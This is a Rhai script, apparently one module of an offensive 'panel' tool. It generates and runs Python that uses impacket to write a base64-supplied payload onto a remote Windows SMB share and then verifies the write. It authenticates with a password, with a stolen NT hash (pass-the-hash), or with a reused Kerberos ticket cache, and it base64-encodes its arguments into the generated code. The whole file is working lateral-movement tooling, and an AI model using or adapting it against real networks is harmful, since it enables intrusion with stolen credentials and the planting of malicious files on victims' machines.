// smb_write.rhai - write a local-ish payload to a remote share path.
// args: panel host share/path domain user secret mode b64_content
// b64_content = base64 of the file bytes (panel-side: convert before calling).

let venv = "./data/ad_bridge";
let host = args[1];
let path = args[2];
let domain = args[3];
let user = args[4];
let secret = args[5];
let mode = args[6];
let b64 = args[7];
if host == "" || path == "" || b64 == "" {
    return "ERROR usage: smb_write panel host share/path domain user secret mode b64_content";
}
let b64_venv = internal_base64_encode(venv);
let b64_host = internal_base64_encode(host);
let b64_path = internal_base64_encode(path);
let b64_domain = internal_base64_encode(domain);
let b64_user = internal_base64_encode(user);
let b64_secret = internal_base64_encode(secret);
let b64_mode = internal_base64_encode(mode);
let b64_b64 = internal_base64_encode(b64);

let code = "import base64 as _b64\n" + "def _b64d(s):\n    return _b64.b64decode(s).decode()\n" + "import os, sys, base64\nvenv, host, path, domain, user, secret, mode, b64 = " + "_b64d(\"" + b64_venv + "\")" + ", " + "_b64d(\"" + b64_host + "\")" + ", " + "_b64d(\"" + b64_path + "\")" + ", " + "_b64d(\"" + b64_domain + "\")" + ", " + "_b64d(\"" + b64_user + "\")" + ", " + "_b64d(\"" + b64_secret + "\")" + ", " + "_b64d(\"" + b64_mode + "\")" + ", __B64__\ntry:\n    from impacket.smbconnection import SMBConnection\n    share, _, fpath = path.partition('/')\n    data = base64.b64decode(b64)\n    if mode.startswith('ccache'):\n        principal = mode.split(':', 1)[1] if ':' in mode else user\n        os.environ['KRB5CCNAME'] = os.path.join(venv, principal + '.ccache')\n        conn = SMBConnection(host, host)\n        conn.kerberosLogin(user, '', domain=domain, kdcHost=host, useCache=True)\n    else:\n        conn = SMBConnection(host, host)\n        if secret.startswith('rc4:'):\n            conn.login(user, '', domain=domain, nthash=secret[4:])\n        else:\n            pw = secret[3:] if secret.startswith('pw:') else secret\n            conn.login(user, pw, domain=domain)\n    sent = [False]\n    def cb(m):\n        if sent[0]: return b''\n        sent[0] = True\n        return data\n    conn.putFile(share, fpath, cb)\n    back = []\n    conn.getFile(share, fpath, back.append)\n    ok = b''.join(back) == data\n    print('SMB_WRITE_OK bytes=' + str(len(data)) + ' verified=' + str(ok))\nexcept Exception as e:\n    print('SMB_WRITE_ERR ' + str(e)[:300])\n";
return internal_python_in_venv(venv, code);
